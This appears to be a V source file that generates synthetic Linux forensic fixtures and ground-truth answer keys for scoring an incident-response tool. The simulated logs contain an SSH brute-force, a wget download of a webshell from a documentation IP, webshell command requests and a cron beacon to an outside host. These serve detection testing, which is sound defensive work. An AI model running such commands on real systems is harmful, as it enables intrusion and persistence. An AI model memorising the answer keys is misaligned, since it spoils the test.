module find_evil_sans_agentic_ir

import vjson_scalar
import os

pub fn create_fixture(root string) !FixtureManifest {
	os.mkdir_all(root)!
	write_fixture_files(root)!
	truth := attack_ground_truth(default_case_id)
	return write_fixture_manifest(root, default_case_id,
		'SIFT/Linux SSH intrusion with webshell and cron persistence', truth)!
}

pub fn create_noisy_fixture(root string) !FixtureManifest {
	os.mkdir_all(root)!
	write_fixture_files(root)!
	append_noise(root)!
	truth := attack_ground_truth(noisy_case_id)
	return write_fixture_manifest(root, noisy_case_id,
		'SIFT/Linux SSH intrusion with benign administrator noise', truth)!
}

pub fn create_benign_fixture(root string) !FixtureManifest {
	os.mkdir_all(root)!
	write_benign_fixture_files(root)!
	truth := GroundTruth{
		case_id:              benign_case_id
		expected_finding_ids: []
		expected_iocs:        []
		notes:                [
			'Synthetic negative-control fixture with routine admin activity.',
			'The correct behavior is zero findings and zero hallucinations.',
		]
	}
	return write_fixture_manifest(root, benign_case_id, 'SIFT/Linux benign administrator control',
		truth)!
}

pub fn create_fixture_suite(root string) ![]FixtureManifest {
	os.mkdir_all(root)!
	return [
		create_fixture(os.join_path(root, default_case_id))!,
		create_noisy_fixture(os.join_path(root, noisy_case_id))!,
		create_benign_fixture(os.join_path(root, benign_case_id))!,
	]
}

fn attack_ground_truth(case_id string) GroundTruth {
	return GroundTruth{
		case_id:              case_id
		expected_finding_ids: ['ssh_bruteforce', 'successful_login_after_bruteforce',
			'sudo_privilege_escalation', 'persistence_cron', 'webshell_dropper', 'outbound_c2']
		expected_iocs:        ['198.51.100.23', '203.0.113.45', 'evil.php', 'backup-sync']
		notes:                [
			'Synthetic SIFT/Linux fixture; safe RFC 5737 example IPs only.',
			'Ground truth is intentionally compact so judges can audit scoring by hand.',
		]
	}
}

fn write_fixture_manifest(root string, case_id string, title string, truth GroundTruth) !FixtureManifest {
	os.write_file(os.join_path(root, 'ground_truth.json'), vjson_scalar.encode_pretty(truth))!
	files := hash_tree(root)!
	manifest := FixtureManifest{
		schema_version: schema_version
		case_id:        case_id
		title:          title
		root:           normalize_path(root)
		files:          files
		ground_truth:   truth
	}
	os.write_file(os.join_path(root, 'fixture_manifest.json'), vjson_scalar.encode_pretty(manifest))!
	return manifest
}

fn write_fixture_files(root string) ! {
	paths := fixture_paths(root)
	for path in paths {
		os.mkdir_all(os.dir(path))!
	}
	os.write_file(os.join_path(root, 'var/log/auth.log'), auth_log_fixture())!
	os.write_file(os.join_path(root, 'var/log/syslog'), syslog_fixture())!
	os.write_file(os.join_path(root, 'var/log/apache2/access.log'), access_log_fixture())!
	os.write_file(os.join_path(root, 'home/analyst/.bash_history'), bash_history_fixture())!
	os.write_file(os.join_path(root, 'etc/cron.d/backup-sync'), cron_fixture())!
	os.write_file(os.join_path(root, 'proc/net/tcp_snapshot.txt'), tcp_snapshot_fixture())!
	os.write_file(os.join_path(root, 'README_SIFT_LINUX_FIXTURE.md'), fixture_readme())!
}

fn fixture_paths(root string) []string {
	return [
		os.join_path(root, 'var/log/auth.log'),
		os.join_path(root, 'var/log/syslog'),
		os.join_path(root, 'var/log/apache2/access.log'),
		os.join_path(root, 'home/analyst/.bash_history'),
		os.join_path(root, 'etc/cron.d/backup-sync'),
		os.join_path(root, 'proc/net/tcp_snapshot.txt'),
	]
}

fn auth_log_fixture() string {
	return
		['May 30 02:11:01 sift sshd[1121]: Failed password for invalid user admin from 198.51.100.23 port 51222 ssh2', 'May 30 02:11:08 sift sshd[1122]: Failed password for root from 198.51.100.23 port 51224 ssh2', 'May 30 02:11:15 sift sshd[1123]: Failed password for analyst from 198.51.100.23 port 51225 ssh2', 'May 30 02:12:02 sift sshd[1130]: Accepted password for analyst from 198.51.100.23 port 51231 ssh2', 'May 30 02:13:44 sift sudo: analyst : TTY=pts/0 ; PWD=/home/analyst ; USER=root ; COMMAND=/usr/bin/cp /tmp/evil.php /var/www/html/evil.php', 'May 30 02:15:10 sift sudo: analyst : TTY=pts/0 ; PWD=/home/analyst ; USER=root ; COMMAND=/usr/bin/systemctl restart apache2'].join('\n') +
		'\n'
}

fn syslog_fixture() string {
	return
		['May 30 02:13:11 sift kernel: audit: type=EXECVE msg=audit(1780107191.312:44): argc=3 a0="wget" a1="http://203.0.113.45/payload" a2="-O/tmp/evil.php"', 'May 30 02:13:40 sift systemd[1]: Started Session 18 of user analyst.', 'May 30 02:16:00 sift CRON[1199]: (root) CMD (/usr/local/bin/backup-sync --beacon 203.0.113.45)', 'May 30 02:18:20 sift kernel: audit: type=PATH msg=audit(1780107500.931:51): item=0 name="/var/www/html/evil.php"'].join('\n') +
		'\n'
}

fn access_log_fixture() string {
	line1 := '198.51.100.23 - - [30/May/2026:02:14:02 +0000] "GET /evil.php?cmd=id HTTP/1.1" 200 41 "-" "curl/8.1"'
	line2 := '198.51.100.23 - - [30/May/2026:02:14:33 +0000] "GET /evil.php?cmd=whoami HTTP/1.1" 200 8 "-" "curl/8.1"'
	line3 := '192.0.2.10 - - [30/May/2026:02:20:00 +0000] "GET /index.html HTTP/1.1" 200 232 "-" "Mozilla/5.0"'
	return [line1, line2, line3].join('\n') + '\n'
}

fn bash_history_fixture() string {
	return
		['wget http://203.0.113.45/payload -O /tmp/evil.php', 'sudo cp /tmp/evil.php /var/www/html/evil.php', 'echo "* * * * * root /usr/local/bin/backup-sync --beacon 203.0.113.45" | sudo tee /etc/cron.d/backup-sync', 'sudo systemctl restart apache2'].join('\n') +
		'\n'
}

fn cron_fixture() string {
	return '* * * * * root /usr/local/bin/backup-sync --beacon 203.0.113.45\n'
}

fn tcp_snapshot_fixture() string {
	return
		['local_address remote_address state process', '10.0.2.15:49822 203.0.113.45:443 ESTABLISHED backup-sync', '10.0.2.15:22 198.51.100.23:51231 ESTABLISHED sshd'].join('\n') +
		'\n'
}

fn fixture_readme() string {
	return '# SIFT/Linux Fixture\n\nSynthetic Linux evidence tree for offline SIFT testing. Copy the directory into a SIFT workstation or run the V CLI directly against this root. All IPs use documentation ranges.\n'
}

fn append_noise(root string) ! {
	auth_path := os.join_path(root, 'var/log/auth.log')
	os.write_file(auth_path, os.read_file(auth_path)! + benign_auth_log_fixture())!
	syslog_path := os.join_path(root, 'var/log/syslog')
	os.write_file(syslog_path, os.read_file(syslog_path)! + benign_syslog_fixture())!
	access_path := os.join_path(root, 'var/log/apache2/access.log')
	os.write_file(access_path, os.read_file(access_path)! + benign_access_log_fixture())!
}
